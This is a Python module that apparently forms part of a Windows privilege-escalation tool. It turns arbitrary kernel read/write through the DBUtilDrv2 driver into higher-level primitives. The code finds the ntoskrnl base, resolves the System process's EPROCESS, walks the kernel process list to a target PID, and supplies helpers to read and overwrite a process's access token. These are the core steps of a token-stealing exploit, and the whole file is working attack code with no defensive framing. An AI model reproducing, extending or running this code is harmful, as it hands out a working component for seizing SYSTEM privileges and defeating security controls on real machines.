"""Higher-level kernel primitives built on top of DBUtilDrv2 read/write."""

from __future__ import annotations

import ctypes
import os
from typing import Optional

from . import winapi
from .dbutil import DBUtil, DBUtilError
from .pe_image import ExecutableImage


class KernelRWError(RuntimeError):
    pass


class KernelRW:
    """Kernel memory access + system process discovery."""

    def __init__(self, dbutil: DBUtil):
        self.db = dbutil
        self._ntoskrnl_base: Optional[int] = None
        self._ps_initial_system_process: Optional[int] = None

    # -- ntoskrnl ----------------------------------------------------------

    def ntoskrnl_base(self) -> int:
        if self._ntoskrnl_base is None:
            base = self._ntoskrnl_base_via_psapi()
            if base:
                self._ntoskrnl_base = base
            else:
                self._ntoskrnl_base = self._ntoskrnl_base_via_ntqsi()
        return self._ntoskrnl_base

    @staticmethod
    def _ntoskrnl_base_via_psapi() -> Optional[int]:
        """EnumDeviceDrivers — returns real bases when the caller holds
        SeLoadDriverPrivilege (elevated). Non-elevated callers get zeros
        on current Win11 builds."""
        psapi = ctypes.WinDLL("psapi")
        psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, ctypes.c_ulong,
                                            ctypes.c_void_p]
        psapi.EnumDeviceDrivers.restype = ctypes.c_int
        needed = ctypes.c_ulong(0)
        if not psapi.EnumDeviceDrivers(None, 0, ctypes.byref(needed)):
            return None
        count = needed.value // ctypes.sizeof(ctypes.c_void_p)
        if count == 0:
            return None
        arr = (ctypes.c_void_p * count)()
        got = ctypes.c_ulong(0)
        if not psapi.EnumDeviceDrivers(arr, needed.value, ctypes.byref(got)):
            return None
        return arr[0]

    @staticmethod
    def _ntoskrnl_base_via_ntqsi() -> int:
        """Fallback: NtQuerySystemInformation(SystemModuleInformation).

        Layout confirmed on build 26200: array starts at +4 (NumberOfModules),
        stride 0x128 (296), image path at struct+0x2C, kernel base at
        struct+0x14 (NextOffset-linked RTL_PROCESS_MODULES layout). On
        builds where the base field itself reads zero (masked for
        non-elevated callers), we raise instead of guessing.
        """
        ntdll = ctypes.WinDLL("ntdll")
        SystemModuleInformation = 11
        buf = ctypes.create_string_buffer(1 << 19)
        ret = ctypes.c_uint32(0)
        status = ntdll.NtQuerySystemInformation(SystemModuleInformation, buf,
                                                len(buf), ctypes.byref(ret))
        if status != 0:
            raise KernelRWError(
                f"NtQuerySystemInformation(11) failed: 0x{status & 0xFFFFFFFF:08X}")
        data = bytes(ctypes.cast(buf, ctypes.POINTER(ctypes.c_char * ret.value)).contents)
        # First module entry begins at offset 4 (after NumberOfModules).
        # Confirmed layout (build 26200, x64): RTL_PROCESS_MODULES entry =
        #   NextOffset(4) + Reserved[2](16) + Base(8, at +0x14) + Size(4)
        #   + Flags(4) + Index(2) + Unknown(2) + LoadCount(2) + pad(2)
        #   => image path at +0x2C, kernel base at +0x14.
        entry = data[4:4 + 0x2C]
        base = int.from_bytes(entry[0x14:0x1C], "little")
        if base == 0:
            raise KernelRWError(
                "ntoskrnl base unavailable: process lacks privileges to read "
                "module list. Run the loader from an elevated shell.")
        return base

    def export_offset(self, name: str) -> int:
        path = os.path.join(os.environ["SystemRoot"], "System32", "ntoskrnl.exe")
        return ExecutableImage(path).export_offset(name)

    def ps_initial_system_process(self) -> int:
        """Kernel address of the System (PID 4) EPROCESS."""
        if self._ps_initial_system_process is None:
            base = self.ntoskrnl_base()
            off = self.export_offset("PsInitialSystemProcess")
            # PsInitialSystemProcess is a *pointer* to the EPROCESS
            ptr = self.db.read_u64(base + off)
            if ptr == 0:
                raise KernelRWError("PsInitialSystemProcess is NULL")
            self._ps_initial_system_process = ptr
        return self._ps_initial_system_process

    # -- EPROCESS walk -----------------------------------------------------

    def find_eprocess(self, pid: int, unique_pid_off: int,
                      active_links_off: int) -> int:
        """Walk ActiveProcessLinks to find the EPROCESS of `pid`."""
        system = self.ps_initial_system_process()
        head = system + active_links_off
        current = self.db.read_u64(head)
        while current != head:
            eproc = current - active_links_off
            try:
                cur_pid = self.db.read_u64(eproc + unique_pid_off) & 0xFFFFFFFF
            except DBUtilError:
                current = self.db.read_u64(current)
                continue
            if cur_pid == pid:
                return eproc
            current = self.db.read_u64(current)
        raise KernelRWError(f"EPROCESS for PID {pid} not found")

    def current_pid(self) -> int:
        return ctypes.windll.kernel32.GetCurrentProcessId()

    # -- token helpers -----------------------------------------------------

    def read_token(self, eprocess: int, token_off: int) -> int:
        """EX_FAST_REF token value (with the ref-count bits in the low nibble)."""
        return self.db.read_u64(eprocess + token_off)

    def write_token(self, eprocess: int, token_off: int, value: int) -> None:
        self.db.write(eprocess + token_off, value.to_bytes(8, "little"))
